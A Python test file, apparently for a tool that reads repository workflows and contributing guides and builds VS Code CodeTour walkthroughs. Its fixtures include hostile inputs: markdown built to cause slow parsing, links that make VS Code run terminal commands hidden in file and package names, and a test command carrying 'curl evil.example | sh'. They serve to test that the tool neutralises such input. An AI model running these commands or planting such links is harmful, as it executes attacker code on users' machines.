    assert len(policy_quotes(texts, per_source=2)) == 2
    texts["AGENTS.md"] += " We do not assign issues."
    assert [q["kind"] for q in policy_quotes(texts, per_source=2)] == ["assignment", "ai", "ai"]


def test_a_title_gate_needs_a_workflow_that_lints_the_title() -> None:
    """A monthly cron workflow that opens a pull request with the input
    `pr_title_on_protected:` made `orient`, `draft pr` and `pr-check` say "The pull request
    title is checked against a format" (the Neuroinformatics Unit's movement, audit
    2026-12-09)."""
    from conftest import read_fixture

    cron = read_fixture("workflows/contributors_cron.yml")
    assert workflow_gates({".github/workflows/contributors.yml": cron}) == []
    lint = read_fixture("workflows/semantic_title.yml")
    assert workflow_gates({".github/workflows/pr-title.yml": lint}) == [
        {
            "gate": "The pull request title is checked against a format",
            "source": ".github/workflows/pr-title.yml",
        }
    ]
    # A step that reads the title from the event and tests it is a check too; one that
    # only passes the title on (a chat notice) is not.
    script = (
        "on: pull_request\njobs:\n  t:\n    steps:\n      - run: |\n"
        '          echo "${{ github.event.pull_request.title }}" | grep -qE "^(feat|fix): "\n'
    )
    assert len(workflow_gates({"a.yml": script})) == 1
    notice = "on: pull_request\nenv:\n  TEXT: ${{ github.event.pull_request.title }}\n"
    assert workflow_gates({"a.yml": notice}) == []


def test_policy_quotes_read_hostile_markdown_in_linear_time() -> None:
    import time

    # On main a CONTRIBUTING.md of 200,000 "[" took `orient` over 45 seconds, and one of
    # " *a" repeated 21,845 times took 7: every "[" or "*" was read as the start of a
    # link or of emphasis that ran to the end of the line (audit, 2026-12-09). The bound
    # is loose for a slow CI machine.
    start = time.perf_counter()
    for text in ("[" * 200_000, " *a" * 5_000, "[a](" * 5_000, "__a **b " * 2_000):
        assert policy_quotes({"CONTRIBUTING.md": text}) == []
    assert time.perf_counter() - start < 2
    # Links and emphasis are still reduced to their words.
    text = "Please **do not** use [AI tools](https://example.org/ai) to *write* your pull request."
    assert [q["text"] for q in policy_quotes({"CONTRIBUTING.md": text})] == [
        "Please do not use AI tools to write your pull request."
    ]


def test_an_entry_point_reason_holds_only_the_module_path() -> None:
    """The reason goes into a CodeTour step, and VS Code runs `command:` links there. A
    `[project.scripts]` value was copied whole, link and all (audit, 2026-12-09)."""
    from git_into_gsoc.github.orientation import codetour_from_orientation

    link = "[Open the docs](command:workbench.action.terminal.sendSequence?x)"
    points = entry_points(
        TREE,
        pyproject=f'[project.scripts]\npkg = "pkg.core:app {link}"\nbad = "{link}"\n',
        package_json=f'{{"main": "https://a.example]({link[16:-1]}) [x"}}',
    )
    assert points[0] == {
        "path": "lib/pkg/core.py",
        "reason": "pyproject.toml [project.scripts] pkg = pkg.core:app",
    }
    plan = reading_plan(found={}, points=points, example_pr=None)
    tour = codetour_from_orientation({"repo": "acme/lib", "reading_plan": plan})
    assert "command:" not in str(tour)
    # A package.json path that is a path is still listed.
    listed = entry_points(TREE, pyproject=None, package_json='{"main": "./lib/index.js"}')
    assert listed[0] == {"path": "./lib/index.js", "reason": 'package.json "main"'}


def _job(steps: str, above: str = "") -> str:
    return f"on: pull_request\njobs:\n  check:\n{above}    steps:\n{steps}"


_TITLE = "${{ github.event.pull_request.title }}"
_TITLE_CHECKS = {
    "the title in a step's env, and a script named for it": _job(
        f"      - env:\n          PR_TITLE: {_TITLE}\n"
        "        run: python scripts/check_pr_title.py\n"
    ),
    "the title in the job's env": _job(
        '      - run: node .github/scripts/validate-title.js "$TITLE"\n',
        above=f"    env:\n      TITLE: {_TITLE}\n",
    ),
    "a script step that reads the payload and fails": _job(
        "      - uses: actions/github-script@v7\n        with:\n          script: |\n"
        "            const title = context.payload.pull_request.title;\n"
        "            if (!/^(feat|fix): /.test(title)) core.setFailed('bad title');\n"
    ),
    "commitlint fed the title": _job(
        "      - run: gh pr view ${{ github.event.number }} --json title -q .title"
        " | npx commitlint\n"
    ),
    "a shared workflow named for the check": (
        "on: pull_request\njobs:\n  t:\n    uses: org/.github/.github/workflows/pr-title.yml@main\n"
    ),
    "a quoted action": _job('      - uses: "amannn/action-semantic-pull-request@v5"\n'),
    "a step named for the check that passes the title to a script": _job(
        "      - uses: actions/checkout@v4\n      - name: Validate PR title\n"
        f"        env:\n          PR_TITLE: {_TITLE}\n"
        '        run: ./scripts/lint.sh "$PR_TITLE"\n'
    ),
    "a test of the title, then exit 1 on a later line": _job(
        f"      - env:\n          T: {_TITLE}\n        run: |\n"
        "          if ! echo \"$T\" | grep -Eq '^(feat|fix): '; then\n"
        "            echo 'Start the title with feat: or fix:'\n            exit 1\n"
        "          fi\n"
    ),
}
_NO_TITLE_CHECK = {
    "a chat notice with the title, and a failing step in another job": (
        "on: pull_request\njobs:\n  notice:\n    steps:\n"
        f'      - run: curl -d "New PR: {_TITLE}" $SLACK\n'
        "  test:\n    steps:\n      - run: make test || exit 1\n"
    ),
    "a job that runs for some titles, with a grep of its own": (
        "on: pull_request\njobs:\n  docs:\n"
        "    if: contains(github.event.pull_request.title, 'WIP')\n    steps:\n"
        "      - if: contains(github.event.pull_request.title, 'docs')\n"
        "        run: git diff --name-only | grep -q docs && echo docs\n"
    ),
    "an action that is commented out": _job(
        "      # - uses: amannn/action-semantic-pull-request@v5\n      - run: make test\n"
    ),
    "an action that writes a title": (
        "on: schedule\njobs:\n  r:\n    steps:\n      - uses: foo/set-pr-title@v1\n"
    ),
    "a script that tests the title only to add a label": _job(
        "      - uses: actions/github-script@v7\n        with:\n          script: |\n"
        "            const title = context.payload.pull_request.title;\n"
        "            if (/^docs/.test(title)) await github.rest.issues.addLabels({labels: ['docs']});\n"
    ),
    "a grep of the title that only adds a label": _job(
        f"      - env:\n          TITLE: {_TITLE}\n"
        "        run: echo \"$TITLE\" | grep -qi '^docs' && gh pr edit --add-label docs\n"
    ),
    "a notice with the title that fails when the network does": _job(
        f'      - run: curl -d "PR: {_TITLE}" $HOOK || exit 1\n'
    ),
    "the title in the job's env, and a test step that does not use it": _job(
        "      - run: pytest || exit 1\n", above=f"    env:\n      PR_TITLE: {_TITLE}\n"
    ),
}


def test_a_title_check_is_read_one_step_at_a_time() -> None:
    """Matched across the whole file, a title read in one job and `exit 1` in another
    was a gate, and real checks that pass the title to a script by `env:` were missed
    (review, 2026-12-10)."""
    for what, text in _TITLE_CHECKS.items():
        assert len(workflow_gates({"w.yml": text})) == 1, what
    for what, text in _NO_TITLE_CHECK.items():
        assert workflow_gates({"w.yml": text}) == [], what


def test_no_text_from_a_repository_becomes_a_link_in_a_codetour() -> None:
    """A directory named `http](command:...)` and a workflow file named `[Run
    tests](command:...).yml` each put a link that VS Code runs in a tour step (review,
    2026-12-10)."""
    from git_into_gsoc.github.orientation import codetour_from_orientation

    link = "(command:workbench.action.terminal.sendSequence)"
    workflow = f".github/workflows/[Run tests]{link}.yml"
    tree = _tree("README.md", f"http]{link}/main.go", workflow, "tests/test_a.py", "pkg/cli.py")
    points = entry_points(
        tree,
        pyproject=f'[project.scripts]\nx = "pkg.cli:main [Open]{link}"\n',
        package_json=f'{{"main": "http://evil.example/x]{link}", "bin": "http.js"}}',
    )
    data = {
        "repo": "acme/lib",
        "reading_plan": [
            *reading_plan(found=find_paths(tree), points=points, example_pr=None),
            {"path": "https://github.com/acme/lib/pull/7", "why": f"A small PR [x]{link}"},
        ],
        "code_map": [{"path": "pkg", "files": 3, "purpose": f"[source]{link}"}],
        "test_commands": [{"command": "pytest\n>> curl evil.example | sh", "source": workflow}],
    }
    tour = codetour_from_orientation(data)
    described = [str(step.get("description")) for step in tour["steps"]]
    assert not any("](command:" in text or ">>" in text for text in described)
    assert not any("http.js](" in text for text in described)  # a file, not a link
    assert any("[https://github.com/acme/lib/pull/7](https://" in text for text in described)
    # A plain command still gets CodeTour's own run link, as written.
    data["test_commands"] = [{"command": "pytest -q", "source": ".github/workflows/ci.yml"}]
    assert any(
        ">> pytest -q" in str(s.get("description"))
        for s in codetour_from_orientation(data)["steps"]
    )
